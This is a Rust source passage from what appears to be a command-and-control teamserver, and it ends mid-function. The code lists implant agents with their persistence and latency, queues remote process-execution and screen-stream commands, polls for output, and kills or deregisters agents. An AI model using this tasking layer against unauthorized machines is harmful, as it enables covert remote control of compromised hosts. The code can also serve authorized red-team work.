//! agent 业务命令：执行、详情、任务状态、列表、注销。
//!
//! 这一层是旧 REST 会话端点的单进程替身：`dispatch/mod.rs` 已经把
//! `CoreCommand` 拆成具体参数，本文件只做四件事 —— 查注册表、拼
//! `AgentTaskInfo`、交给 `execute_agent_task` 入队、读应答并整理成旧前端
//! 认识的 JSON 形状。Demon 的线格式（字段顺序、base64、大小端）全部由
//! `smartlink_core::agent_tasks` 负责，这里不碰任何一个协议字节。
//!
//! 业务读写收口在 `Core` 的强类型方法（[`Core::agent_list`]、
//! [`Core::agent_show`]、[`Core::agent_exec`]、[`Core::agent_send_raw`] 等），
//! 本文件的 JSON 路由与 `master` 的 Tauri 命令都只是参数解析与结果序列化。

use std::collections::HashMap;
use std::sync::{LazyLock, Mutex};
use std::time::Duration;

use red_cell_common::AgentRecord;
use red_cell_common::app_event::{AppEvent, EventMeta, EventPayload};
use red_cell_common::asset::{ASSET_ID_LEN, encode_put, sha256_id};
use red_cell_common::demon::{COMMAND_PROC_CREATE_ID, DemonCommand};
use red_cell_common::operator::{AgentTaskInfo, FlatInfo};
use serde::Serialize;
use serde_json::Value;
use smartlink_core::agents::AgentKind;
use smartlink_core::ai::tools::runtime::{AgentKillMode, parse_agent_task_info};
use smartlink_core::ai::types::ToolError;
use smartlink_core::{
    AgentResponseRecord, execute_agent_task, handle_agent_remove, next_task_id, now_rfc3339,
    parse_agent_id,
};
use tokio::time::{Instant, sleep};
use tracing::{info, warn};

use super::{
    Core, DEFAULT_RING_FRAMES, EXEC_POLL_INTERVAL, LOCAL_ACTOR, MAX_RING_FRAMES,
    normalize_exec_timeout,
};

/// 写进 `demon_id` 的十六进制宽度。
///
/// 注册表键、应答消息里的 `DemonID`、`parse_agent_id` 都按 8 位十六进制
/// 解析，这里保持同一形状，避免同一条任务在日志与 UI 里出现两种写法。
const DEMON_ID_HEX_WIDTH: usize = 8;

/// `command_line` 的回显前缀，与旧会话命令的展示口径一致。
const EXEC_COMMAND_LINE_PREFIX: &str = "agent exec ";

/// `CommandProc` 的 create 子命令名。
///
/// `proc_subcommand` 同时接受数字 `"4"` 与字符串 `"create"`，这里用可读的
/// 名字，便于日志和 UI 回显辨认。
const PROC_CREATE_SUB_COMMAND: &str = "create";

/// `CommandProc` create 的参数键名。
///
/// 必须塞进 `extra`：`string_field` 只对 `Arguments` / `SubCommand` 做特判，
/// 其余键一律从 `info.extra` 里取。
/// 进程创建子命令的明文命令行字段名（零 Base64）。
const PROC_COMMAND_FIELD: &str = "Command";

/// 终止命令的 `command` 字段取值；`is_exit_command` 认这个别名。
const KILL_COMMAND_NAME: &str = "kill";

/// 终止命令的 `command_line` 回显。
const KILL_COMMAND_LINE: &str = "kill";

/// 注销消息里的 agent 标识字段名；`handle_agent_remove` 接受两选一。
const AGENT_ID_FIELD: &str = "AgentID";

/// 注销消息里的 Demon 标识字段名。
const DEMON_ID_FIELD: &str = "DemonID";

/// 多条应答拼接成一段文本时的分隔符。
const OUTPUT_LINE_SEPARATOR: &str = "\n";

/// 应答类型里代表失败的那个值。
///
/// core 侧写入的是 `"Error"`（见 `core/src/dispatch/output.rs`），比较时
/// 忽略大小写，避免上游改大小写就漏判。
const ERROR_RESPONSE_TYPE: &str = "error";

/// 任务入队失败时返回给 AI 工具的错误码。
const AGENT_TASK_FAILED: &str = "AGENT_TASK_FAILED";

/// 资产下发键：`(agent_id, process_pid, 槽位名)`。
///
/// 用进程 PID 作为会话代际：agent 重启后即使沿用同一个 agent_id，也会
/// 重新下发资产，避免命中过期的内存缓存判断。
type AssetDispatchKey = (u32, u32, &'static str);
/// 已入队资产的映射表。
type SentAssetMap = HashMap<AssetDispatchKey, [u8; ASSET_ID_LEN]>;
static SENT_ASSETS: LazyLock<Mutex<SentAssetMap>> = LazyLock::new(|| Mutex::new(HashMap::new()));

/// 移除 agent 记录失败时返回给 AI 工具的错误码。
const AGENT_REMOVE_FAILED: &str = "AGENT_REMOVE_FAILED";

/// 读取已落库应答失败时返回给 AI 工具的错误码。
const RESPONSES_READ_FAILED: &str = "AGENT_RESPONSES_READ_FAILED";

/// 序列化注册表快照失败时返回给 AI 工具的错误码。
const SERIALIZE_FAILED: &str = "SERIALIZE_FAILED";

/// 应答 `extra` 里记录进程退出码的键名。
///
/// Demon 侧原样大写写入，读取时不做大小写归一，避免掩盖协议偏差。
const EXIT_CODE_FIELD: &str = "ExitCode";

/// UDP/KCP 直传输入命令成功时回显的任务号占位。
const UDP_KCP_INPUT_TASK_ID: &str = "udp-kcp";

/// UDP/KCP 直传剪贴板命令成功时回显的任务号占位。
const UDP_KCP_CLIPBOARD_TASK_ID: &str = "udp-kcp-clipboard";

/// 原始二进制命令走 UDP/KCP 直传时回执里的传输通道名。
const UDP_KCP_TRANSPORT: &str = "udp-kcp";

/// 十六进制查表字符集（小写）。
///
/// 手写查表而不是 `format!("{byte:02x}")`：帧内容可能到几十 KB，
/// 逐字节格式化会反复分配，查表只做两次索引和一次 push。
const HEX_DIGITS: [char; 16] =
    ['0', '1', '2', '3', '4', '5', '6', '7', '8', '9', 'a', 'b', 'c', 'd', 'e', 'f'];

/// 每个字节渲染成两个十六进制字符。
const HEX_CHARS_PER_BYTE: usize = 2;

/// 取高半字节需要右移的位数。
const HEX_NIBBLE_SHIFT: u32 = 4;

/// 取低半字节的掩码。
const HEX_LOW_NIBBLE_MASK: u8 = 0x0F;

/// agent 运行期扩展元数据：持久化状态与最近链路延迟。
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AgentRuntimeMeta {
    /// 已确认安装生效的持久化方式列表（如 `["service"]`、`["cron"]`）。
    pub persistence: Vec<String>,
    /// 最近一次观测到的往返延迟（毫秒）；未知时为 `None`。
    pub rtt_ms: Option<u32>,
    /// 延迟来源标签（`"kcp"` / `"tcp"`）；无延迟时为 `None`。
    pub rtt_source: Option<&'static str>,
}

/// agent 列表项：序列化成数组
/// `[AgentRecord, listener_name, AgentKind, AgentRuntimeMeta]`。
///
/// 前三项与旧 REST 三元组逐位兼容，第四项追加运行态持久化与延迟摘要。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentListEntry(
    /// agent 快照记录（`AgentRecord`）。
    pub AgentRecord,
    /// 接收该 agent 回连的 listener 名称。
    pub String,
    /// agent 家族字符串：`Demon` / `Archon` / `Phantom` / `Specter`。
    pub &'static str,
    /// 运行态扩展元数据（持久化方式列表与延迟）。
    pub AgentRuntimeMeta,
);

/// `agent.exec` 的同步等待结果（仅 `wait = true` 时出现）。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentExecWaitResult {
    /// 汇总后的标准输出；没有输出时为空串。
    pub output: String,
    /// 汇总后的错误文本；没有错误时序列化为 `null`。
    pub error: Option<String>,
    /// 是否在超时前拿到应答；超时为 `false`。
    pub completed: bool,
}

/// `agent.exec` 的回执。
///
/// 非等待路径只含 `{task_id, queued_jobs}`；等待路径再摊平
/// `{output, error, completed}`，与旧 JSON 形状逐字段兼容。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentExecResult {
    /// 服务端生成的任务号。
    pub task_id: String,
    /// 实际入队的 job 数量。
    pub queued_jobs: usize,
    /// 同步等待结果；`wait = false` 时不序列化任何额外字段。
    #[serde(flatten, skip_serializing_if = "Option::is_none")]
    pub wait: Option<AgentExecWaitResult>,
}

/// 原始二进制命令入队回执。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentSendRawResult {
    /// 任务号；走 UDP/KCP 直传时是固定占位（`udp-kcp` / `udp-kcp-clipboard`）。
    pub task_id: String,
    /// 实际入队的 job 数量。
    pub queued_jobs: usize,
    /// 传输通道；仅 UDP/KCP 直传成功时出现，HTTP 队列路径不序列化。
    #[serde(skip_serializing_if = "Option::is_none")]
    pub transport: Option<&'static str>,
}

/// `agent.task` 完整任务体入队回执。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentTaskResult {
    /// 归一化后的 8 位大写十六进制 agent 标识。
    pub agent_id: String,
    /// 任务号；调用方缺省时由服务端补的 8 位十六进制。
    pub task_id: String,
    /// 实际入队的 job 数量。
    pub queued_jobs: usize,
}

/// 任务派发上下文回执。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentTaskStatus {
    /// 派发请求号。
    pub request_id: u32,
    /// 任务号。
    pub task_id: String,
    /// 操作员命令行回显。
    pub command_line: String,
    /// 任务入队时间（UTC RFC 3339）。
    pub created_at: String,
    /// 发起任务的操作员标识（单机固定为 `local`）。
    pub operator: String,
}

/// 注销 agent 的回执；未发生的字段不序列化，保持旧 JSON 形状。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentKillResult {
    /// 归一化后的 8 位大写十六进制 agent 标识。
    pub agent_id: String,
    /// 实际执行的终止模式（`graceful` / `force` / `deregister`）。
    pub mode: &'static str,
    /// 下发终止命令生成的任务号；`deregister` 模式不下发命令，字段不出现。
    #[serde(skip_serializing_if = "Option::is_none")]
    pub task_id: Option<String>,
    /// 终止命令入队的 job 数量；`deregister` 模式不出现。
    #[serde(skip_serializing_if = "Option::is_none")]
    pub queued_jobs: Option<usize>,
    /// 是否同步删除了服务端记录；`graceful` 模式不出现。
    #[serde(skip_serializing_if = "Option::is_none")]
    pub removed: Option<bool>,
}

/// `agent.output` 的一页应答记录。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentOutputPage {
    /// 本次返回的条目数。
    pub total: usize,
    /// 应答条目，按数据库主键升序。
    pub entries: Vec<AgentOutputEntry>,
}

/// 单条已落库应答，字段形状对齐旧 REST 的 `AgentOutputEntry`。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentOutputEntry {
    /// 数据库主键；旧记录缺失时按 0 回显。
    pub id: i64,
    /// 关联任务号。
    pub task_id: Option<String>,
    /// 回调命令号。
    pub command_id: u32,
    /// 原请求号。
    pub request_id: u32,
    /// 应答类型（`Output` / `Error` 等）。
    pub response_type: String,
    /// 状态文本。
    pub message: String,
    /// 原始输出文本。
    pub output: String,
    /// 操作员命令行。
    pub command_line: Option<String>,
    /// 操作员标识。
    pub operator: Option<String>,
    /// 接收时间（UTC RFC 3339）。
    pub received_at: String,
    /// 从 `extra.ExitCode` 解析出的退出码；没有退出码时为 `null`。
    pub exit_code: Option<i32>,
}

/// 最近收发原始帧快照。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentPacketRing {
    /// 归一化后的 8 位大写十六进制 agent 标识。
    pub agent_id: String,
    /// 实际采用的每方向帧数（已按上限夹紧）。
    pub n: u8,
    /// 按时间顺序合并的帧列表。
    pub frames: Vec<AgentPacketRingFrame>,
}

/// 单帧原始载荷。
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AgentPacketRingFrame {
    /// 传输方向：`rx`（agent → 服务端）或 `tx`（服务端 → agent）。
    pub direction: &'static str,
    /// 帧序号；旧实现没有序号时为 `null`。
    pub seq: Option<u64>,
    /// 原始字节的小写十六进制文本。
    pub bytes_hex: String,
}

/// 把 agent id 渲染成注册表 / 线上消息统一的 8 位大写十六进制。
fn demon_id_hex(agent_id: u32) -> String {
    format!("{:0width$X}", agent_id, width = DEMON_ID_HEX_WIDTH)
}

/// 构造操作台 agent 任务消息头。
///
/// 事件族固定为 `Session`（操作台会话事件），子事件由广播时的
/// `AppEvent::AgentTask` 决定；时间戳走进程内统一时钟；单用户模式
/// 没有一次性消息，`OneTime` 留空。`User` 会被 `execute_agent_task` 用
/// 调用方传入的 actor 覆盖，这里先写入同一个值保持自洽。
fn task_meta() -> EventMeta {
    EventMeta::new(LOCAL_ACTOR, now_rfc3339())
}

/// 解析外部传入的 agent 标识；失败统一映射成参数错误。
///
/// `parse_agent_id` 只认十六进制（可带 `0x` 前缀），所以内部传出去的
/// `demon_id` 必须是 [`demon_id_hex`] 的形状，不能是十进制字符串。
fn parse_agent_or_invalid(agent_id: &str) -> Result<u32, ToolError> {
    parse_agent_id(agent_id)
        .map_err(|error| ToolError::invalid(format!("agent_id 不合法：{error}")))
}

/// 把一条 agent 任务交给 core 编码并入队，返回实际入队的 job 数量。
async fn enqueue_task(core: &Core, info: AgentTaskInfo) -> Result<usize, ToolError> {
    execute_agent_task(&core.agents, &core.bus, LOCAL_ACTOR, EventPayload::new(task_meta(), info))
        .await
        .map_err(|error| ToolError::api(AGENT_TASK_FAILED, error.to_string()))
}

/// 读取某条任务已经落库的应答行。
///
/// `task_id` 精确匹配；`request_id` 只用来兜住「应答行没有 `task_id`」的
/// 历史数据，因此调用方拿得到数值时才传 `Some`。
async fn fetch_responses(
    core: &Core,
    agent_id: u32,
    task_id: &str,
    request_id: Option<u32>,
) -> Result<Vec<AgentResponseRecord>, ToolError> {
    core.db
        .agent_responses()
        .list_correlated_for_task(agent_id, task_id, request_id)
        .await
        .map_err(|error| ToolError::api(RESPONSES_READ_FAILED, error.to_string()))
}

/// 把应答行压成 `(标准输出, 错误文本)`。
///
/// 成功行优先取 `output`，为空时退回 `message`（部分回调只带状态文本）；
/// 失败行反向处理，优先取 `output` 再退回 `message`。空行直接丢弃，避免
/// 返回一串无意义的换行。
fn summarize_responses(responses: &[AgentResponseRecord]) -> (String, Option<String>) {
    let mut lines: Vec<&str> = Vec::new();
    let mut errors: Vec<&str> = Vec::new();

    for record in responses {
        let output = record.output.trim();
        let message = record.message.trim();
        if record.response_type.eq_ignore_ascii_case(ERROR_RESPONSE_TYPE) {
            let text = if output.is_empty() { message } else { output };
            if !text.is_empty() {
                errors.push(text);
            }
            continue;
        }
        let text = if output.is_empty() { message } else { output };
        if !text.is_empty() {
            lines.push(text);
        }
    }

    let output = lines.join(OUTPUT_LINE_SEPARATOR);
    let error = if errors.is_empty() { None } else { Some(errors.join(OUTPUT_LINE_SEPARATOR)) };
    (output, error)
}

/// 组装 `agent exec` 的任务消息（明文 UTF-8 直传，零 Base64）。
///
/// `CommandID` 缺省时为 `4112`（`CommandProc`），补 `SubCommand=create` 与
/// `extra["Command"]` 明文命令行；其它命令号把原始命令行放进 `Arguments`。
fn build_exec_task(agent_id: u32, command: &str, command_id: &str, task_id: &str) -> AgentTaskInfo {
    let mut info = AgentTaskInfo {
        task_id: task_id.to_owned(),
        command_line: format!("{EXEC_COMMAND_LINE_PREFIX}{command}"),
        demon_id: demon_id_hex(agent_id),
        command_id: command_id.to_owned(),
        ..AgentTaskInfo::default()
    };

    if info.command_id == COMMAND_PROC_CREATE_ID {
        info.sub_command = Some(PROC_CREATE_SUB_COMMAND.to_owned());
        // 传给内核的是明文原始命令行（不经过 Base64 编解码往返）。
        info.extra.insert(PROC_COMMAND_FIELD.to_owned(), Value::String(command.to_owned()));
    } else {
        info.arguments = Some(command.to_owned());
    }

    info
}

/// 经 HTTP 任务队列下发原始二进制命令（非 2600 或 UDP 未就绪时的回落路径）。
async fn enqueue_raw_command_via_http(
    core: &Core,
    parsed_agent_id: u32,
    command_id: u32,
    command_line: &str,
    payload: Vec<u8>,
) -> Result<AgentSendRawResult, ToolError> {
    if command_id == u32::from(DemonCommand::CommandScreenStream) {
        smartlink_core::FrameSink::global().reset(parsed_agent_id);
    }

    let task_id = next_task_id();
    let created_at = now_rfc3339();
    let request_id = smartlink_core::agent_tasks::command_enc::random_u32();
    let display_line = if command_line.trim().is_empty() {
        format!("command {command_id}")
    } else {
        command_line.to_owned()
    };

    let job = smartlink_core::Job {
        command: command_id,
        request_id,
        payload,
        command_line: display_line.clone(),
        task_id: task_id.clone(),
        created_at,
        operator: LOCAL_ACTOR.to_owned(),
    };

    core.agents
        .enqueue_job(parsed_agent_id, job)
        .await
        .map_err(|error| ToolError::api(AGENT_TASK_FAILED, error.to_string()))?;

    // 屏幕流启动/停止任务已入 HTTP 队列；若 agent 的独立 UDP/KCP 通道在线，
    // 立刻发一条 ControlWake 让它跳出睡眠并拉取任务，首帧不再等完整 HTTP 休眠。
    if command_id == u32::from(DemonCommand::CommandScreenStream) {
        let _ = core.screen.try_enqueue_kcp_downlink(
            parsed_agent_id,
            smartlink_core::screen_udp_kcp_dispatch::KCP_CHAN_CONTROL_WAKE,
            0,
            Vec::new(),
        );
    }

    let info = AgentTaskInfo {
        task_id: task_id.clone(),
        command_line: display_line,
        demon_id: demon_id_hex(parsed_agent_id),
        command_id: command_id.to_string(),
        ..AgentTaskInfo::default()
    };
    core.bus.broadcast(AppEvent::AgentTask(EventPayload::new(task_meta(), info)));

    info!(
        agent_id = %demon_id_hex(parsed_agent_id),
        command_id,
        task_id = %task_id,
        "agent 原始二进制命令已入队"
    );

    Ok(AgentSendRawResult { task_id, queued_jobs: 1, transport: None })
}

/// 组装终止任务并入队，返回 `(task_id, queued_jobs)`。
///
/// 终止走 `CommandExit`（92）：`is_exit_command` 也认 `command="kill"` 这个
/// 别名，`exit_method` 在 `arguments` 不是 `"process"` 时取 1（常规退出）。
async fn enqueue_kill(core: &Core, agent_id: u32) -> Result<(String, usize), ToolError> {
    let task_id = next_task_id();
    let info = AgentTaskInfo {
        task_id: task_id.clone(),
        command_line: KILL_COMMAND_LINE.to_owned(),
        demon_id: demon_id_hex(agent_id),
        command_id: u32::from(DemonCommand::CommandExit).to_string(),
        command: Some(KILL_COMMAND_NAME.to_owned()),
        ..AgentTaskInfo::default()
    };
    let queued_jobs = enqueue_task(core, info).await?;
    Ok((task_id, queued_jobs))
}

/// 删除 agent 的服务端记录并广播移除事件。
///
/// 复用 `handle_agent_remove`：它内部会走 `AgentRegistry::remove`（清链路、
/// 清请求上下文、删内存项与数据库行、跑清理钩子），并广播
/// `AppEvent::AgentRemove`，不重复实现一遍生命周期。
async fn remove_agent(core: &Core, hex_id: &str) -> Result<(), ToolError> {
    let mut info = FlatInfo::default();
    info.fields.insert(AGENT_ID_FIELD.to_owned(), Value::String(hex_id.to_owned()));
    info.fields.insert(DEMON_ID_FIELD.to_owned(), Value::String(hex_id.to_owned()));

    handle_agent_remove(&core.agents, &core.bus, EventPayload::new(task_meta(), info))
        .await
        .map_err(|error| ToolError::api(AGENT_REMOVE_FAILED, error.to_string()))
}

/// 把强类型结果序列化成会话命令要求的 JSON；失败只可能来自结构实现错误。
fn serialize_result<T: Serialize>(value: &T) -> Result<Value, ToolError> {
    serde_json::to_value(value).map_err(|error| ToolError::api(SERIALIZE_FAILED, error.to_string()))
}

/// 把一条已落库应答压成旧 REST 的 `AgentOutputEntry` 形状。
fn output_entry(record: &AgentResponseRecord) -> AgentOutputEntry {
    // Demon 把退出码塞在 `extra.ExitCode`；缺这个键说明该条不是命令收尾消息。
    // 保持 `null` 而不是省略字段，让调用方能区分「退出码 0」和「没有退出码」。
    let exit_code = record
        .extra
        .as_ref()
        .and_then(|extra| extra.get(EXIT_CODE_FIELD))
        .and_then(Value::as_i64)
        .and_then(|code| i32::try_from(code).ok());

    AgentOutputEntry {
        id: record.id.unwrap_or_default(),
        task_id: record.task_id.clone(),
        command_id: record.command_id,
        request_id: record.request_id,
        response_type: record.response_type.clone(),
        message: record.message.clone(),
        output: record.output.clone(),
        command_line: record.command_line.clone(),
        operator: record.operator.clone(),
        received_at: record.received_at.clone(),
        exit_code,
    }
}

/// 把原始字节渲染成小写十六进制，与旧 `bytes_to_hex` 逐字节 `{byte:02x}` 一致。
fn bytes_to_hex(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len().saturating_mul(HEX_CHARS_PER_BYTE));
    for byte in bytes {
        out.push(HEX_DIGITS[usize::from(byte >> HEX_NIBBLE_SHIFT)]);
        out.push(HEX_DIGITS[usize::from(byte & HEX_LOW_NIBBLE_MASK)]);
    }
    out
}

/// agent 域强类型服务：`Core` 直接暴露真实 Rust 类型，供 Tauri 命令与
/// `agent.*` 会话命令适配层共同调用，业务规则只保留一份。
impl Core {
    /// 列出全部 agent 记录。
    ///
    /// 每项是 `[AgentRecord, listener_name, AgentKind]` 三元组；agent 家族
    /// 取 [`AgentListEntry`] 第三位的字符串（`"Demon"` /
    /// `"Archon"` / `"Phantom"` / `"Specter"`）。
    pub async fn agent_list(&self) -> Result<Vec<AgentListEntry>, ToolError> {
        let agents = self.agents.list_with_runtime_meta().await;
        Ok(agents
            .into_iter()
            .map(|(record, listener, kind, persistence, observed_rtt)| {
                let udp_rtt = self.screen.udp_metrics(record.agent_id).rtt_ms;
                let (rtt_ms, rtt_source) = match udp_rtt {
                    Some(ms) => (Some(ms), Some("kcp")),
                    None => match observed_rtt {
                        Some((ms, source)) => (Some(ms), Some(source)),
                        None => (None, None),
                    },
                };
                AgentListEntry(
                    record,
                    listener,
                    kind.as_str(),
                    AgentRuntimeMeta { persistence, rtt_ms, rtt_source },
                )
            })
            .collect())
    }

    /// 返回单个 agent 的详情。
    pub async fn agent_show(&self, agent_id: &str) -> Result<AgentRecord, ToolError> {
        let agent_id = parse_agent_or_invalid(agent_id)?;
        self.agents
            .get(agent_id)
            .await
            .ok_or_else(|| ToolError::not_found(format!("agent {} 不存在", demon_id_hex(agent_id))))
    }

    /// 向 agent 下发命令；`wait=true` 时轮询到输出或超时。
    ///
    /// 返回形状：`{task_id, queued_jobs}`；`wait=true` 时追加
    /// `{output, error, completed}`。超时不算失败，用 `completed=false` 表达，
    /// 调用方可以拿 `task_id` 继续查 `task_status`。
    pub async fn agent_exec(
        &self,
        agent_id: &str,
        command: &str,
        command_id: Option<&str>,
        wait: bool,
        timeout_secs: u64,
    ) -> Result<AgentExecResult, ToolError> {
        let agent_id = parse_agent_or_invalid(agent_id)?;
        if command.trim().is_empty() {
            return Err(ToolError::invalid("command 不能为空"));
        }

        let command_id = command_id.unwrap_or(COMMAND_PROC_CREATE_ID).trim().to_owned();
        if command_id.is_empty() {
            return Err(ToolError::invalid("command_id 不能为空"));
        }

        let task_id = next_task_id();
        let info = build_exec_task(agent_id, command, &command_id, &task_id);
        let queued_jobs = enqueue_task(self, info).await?;
        let agent_hex = demon_id_hex(agent_id);
        info!(
            agent_id = %agent_hex,
            task_id = %task_id,
            command_id = %command_id,
            queued_jobs,
            wait,
            "agent exec 已入队"
        );

        if !wait {
            return Ok(AgentExecResult { task_id, queued_jobs, wait: None });
        }

        // 0 表示调用方没给超时，回落到默认 30 秒；显式值按 [1, 300] 秒夹紧，
        // 既保证短命令不会被抬到 30 秒，也避免一次工具调用拖成十分钟。
        let timeout_secs = normalize_exec_timeout(timeout_secs);
        // 应答行可能只带 request_id；`next_task_id` 恰好是 8 位十六进制，
        // 能无损还原成数值，解析不了就只按 task_id 匹配。
        let request_id = u32::from_str_radix(&task_id, 16).ok();
        let deadline = Instant::now() + Duration::from_secs(timeout_secs);

        loop {
            if Instant::now() >= deadline {
                warn!(
                    agent_id = %agent_hex,
                    task_id = %task_id,
                    timeout_secs,
                    "agent exec 等待输出超时"
                );
                return Ok(AgentExecResult {
                    task_id,
                    queued_jobs,
                    wait: Some(AgentExecWaitResult {
                        output: String::new(),
                        error: None,
                        completed: false,
                    }),
                });
            }

            sleep(EXEC_POLL_INTERVAL).await;

            let responses = fetch_responses(self, agent_id, &task_id, request_id).await?;
            if responses.is_empty() {
                continue;
            }

            let (output, error) = summarize_responses(&responses);
            info!(
                agent_id = %agent_hex,
                task_id = %task_id,
                response_count = responses.len(),
                "agent exec 收到应答"
            );
            return Ok(AgentExecResult {
                task_id,
                queued_jobs,
                wait: Some(AgentExecWaitResult { output, error, completed: true }),
            });
        }
    }

    /// 返回任务派发上下文。
    ///
    /// 没有上下文说明任务从未派发（或已被清理），按 not_found 返回，方便
    /// 调用方区分「还没轮到」。
    pub async fn agent_task_status(
        &self,
        agent_id: &str,
        task_id: &str,
    ) -> Result<AgentTaskStatus, ToolError> {
        let agent_id = parse_agent_or_invalid(agent_id)?;
        let task_id = task_id.trim();
        if task_id.is_empty() {
            return Err(ToolError::invalid("task_id 不能为空"));
        }

        let (request_id, context) =
            self.agents.request_context_lookup_by_task_id(agent_id, task_id).await.ok_or_else(
                || ToolError::not_found(format!("task `{task_id}` 的派发上下文不存在")),
            )?;

        Ok(AgentTaskStatus {
            request_id,
            task_id: context.task_id,
            command_line: context.command_line,
            created_at: context.created_at,
            operator: context.operator,
        })
    }

    /// 按模式注销 agent。
    ///
    /// 三种语义以 `AgentKillMode` 的注释为准：
    /// - `graceful` 只下发终止命令，记录等 agent 下次回连时移除；
    /// - `force` 下发后立刻删服务端记录；
    /// - `deregister` 不下发命令，只删服务端记录（离线收尸）。
    pub async fn agent_kill(
        &self,
        agent_id: &str,
        mode: AgentKillMode,
    ) -> Result<AgentKillResult, ToolError> {
        let agent_id = parse_agent_or_invalid(agent_id)?;
        let agent_hex = demon_id_hex(agent_id);

        // 先确认存在：否则 graceful 会报入队失败、deregister 会报注册表移除
        // 失败，两条路径的错误码不一致。统一成 not_found 更好排查。
        if self.agents.get(agent_id).await.is_none() {
            return Err(ToolError::not_found(format!("agent {agent_hex} 不存在")));
        }

        match mode {
            AgentKillMode::Graceful => {
                let (task_id, queued_jobs) = enqueue_kill(self, agent_id).await?;
                info!(
                    agent_id = %agent_hex,
                    mode = mode.as_str(),
                    task_id = %task_id,
                    queued_jobs,
                    "已下发 agent 终止命令"
                );
                Ok(AgentKillResult {
                    agent_id: agent_hex,
                    mode: mode.as_str(),
                    task_id: Some(task_id),
                    queued_jobs: Some(queued_jobs),
                    removed: None,
                })
            }
            AgentKillMode::Force => {
                let (task_id, queued_jobs) = enqueue_kill(self, agent_id).await?;
                remove_agent(self, &agent_hex).await?;
                info!(
                    agent_id = %agent_hex,
                    mode = mode.as_str(),
                    task_id = %task_id,
                    queued_jobs,
                    "已下发终止命令并删除 agent 记录"
                );
                Ok(AgentKillResult {
                    agent_id: agent_hex,
                    mode: mode.as_str(),
                    task_id: Some(task_id),
                    queued_jobs: Some(queued_jobs),
                    removed: Some(true),
                })
            }
            AgentKillMode::Deregister => {
                remove_agent(self, &agent_hex).await?;
                info!(agent_id = %agent_hex, mode = mode.as_str(), "已注销 agent 记录");
                Ok(AgentKillResult {
                    agent_id: agent_hex,
                    mode: mode.as_str(),
                    task_id: None,
                    queued_jobs: None,
                    removed: Some(true),
                })
            }
        }
    }

    /// 解析 `agent.task` 的 JSON 参数体为强类型 [`AgentTaskInfo`]。
    ///
    /// 接受平铺任务体与历史包裹形态 `{"task": {...}}`；数字 / 布尔标量
    /// 归一成字符串，缺省 `TaskID` 由服务端补号，缺 `DemonID` / `CommandID`
    /// 直接报参数错误。
    pub fn parse_agent_task_info(params: &Value) -> Result<AgentTaskInfo, ToolError> {
        parse_task_info(params)
    }

    /// 组装 `agent_exec` 结构化扩展命令的任务体。
    ///
    /// `subCommand` / `arguments` / `args` 分别落到 `sub_command` /
    /// `arguments` / `extra["Args"]`；`arguments` 按 `AgentTaskInfo` 的字符串
    /// 契约解析，类型不符时报参数错误。`TaskID` 由服务端补号。
    pub fn build_agent_exec_task_info(
        agent_id: &str,
        command: &str,
        command_id: &str,
        sub_command: Option<String>,
        arguments: Option<Value>,
        args: Option<Value>,
    ) -> Result<AgentTaskInfo, ToolError> {
        let arguments = arguments
            .map(|value| {
                serde_json::from_value::<String>(value)
                    .map_err(|error| ToolError::invalid(format!("agent.task 参数不合法：{error}")))
            })
            .transpose()?;
        let mut info = AgentTaskInfo {
            task_id: next_task_id(),
            command_line: command.to_owned(),
            demon_id: agent_id.to_owned(),
            command_id: command_id.to_owned(),
            sub_command,
            arguments,
            ..AgentTaskInfo::default()
        };
        if let Some(args) = args {
            info.extra.insert(TASK_ARGS_KEY.to_owned(), args);
        }
        Ok(info)
    }

    /// 会话命令 `agent.task`：把完整任务体直接入队。
    ///
    /// 文件浏览、进程列表这类命令需要保留 `Command` / `SubCommand` /
    /// `Arguments` 三段；`agent_exec` 只带命令行字符串，会把这三段丢掉，
    /// 因此单独开一条通道原样透传 `AgentTaskInfo`。
    pub async fn agent_task(&self, info: AgentTaskInfo) -> Result<AgentTaskResult, ToolError> {
        let agent_id = parse_agent_or_invalid(&info.demon_id)?;
        let agent_hex = demon_id_hex(agent_id);
        let task_id = info.task_id.clone();
        let command_id = info.command_id.clone();

        let queued_jobs = enqueue_task(self, info).await?;
        info!(
            agent_id = %agent_hex,
            task_id = %task_id,
            command_id = %command_id,
            queued_jobs,
            "agent task 已入队"
        );

        Ok(AgentTaskResult { agent_id: agent_hex, task_id, queued_jobs })
    }

    /// 读取某台 agent 已落库的回连输出，形状对齐旧 `GET /agents/{id}/output`。
    ///
    /// `since` 是游标：只返回 id 大于它的新应答，调用方按需轮询即可，
    /// 不需要每次重拉全量。
    pub async fn agent_output(
        &self,
        agent_id: &str,
        since: Option<i64>,
    ) -> Result<AgentOutputPage, ToolError> {
        let agent_id = parse_agent_or_invalid(agent_id)?;
        let agent_hex = demon_id_hex(agent_id);
        if self.agents.get(agent_id).await.is_none() {
            return Err(ToolError::not_found(format!("agent {agent_hex} 不存在")));
        }

        let responses =
            self.db.agent_responses().list_for_agent_since(agent_id, since).await.map_err(
                |error| {
                    ToolError::api(RESPONSES_READ_FAILED, format!("读取 agent 应答失败：{error}"))
                },
            )?;

        let entries: Vec<AgentOutputEntry> = responses.iter().map(output_entry).collect();
        Ok(AgentOutputPage { total: entries.len(), entries })
    }

    /// 读取某台 agent 最近的收发原始帧，供排障与协议比对。
    ///
    /// 缺省 5 帧、上限 20 帧，与旧调试端点的 query 归一化一致；0 允许通过
    /// （环为空），调用方只看结构时不必伪造帧数。
    pub async fn agent_packet_ring(
        &self,
        agent_id: &str,
        n: Option<u64>,
    ) -> Result<AgentPacketRing, ToolError> {
        let agent_id = parse_agent_or_invalid(agent_id)?;
        let agent_hex = demon_id_hex(agent_id);
        if self.agents.get(agent_id).await.is_none() {
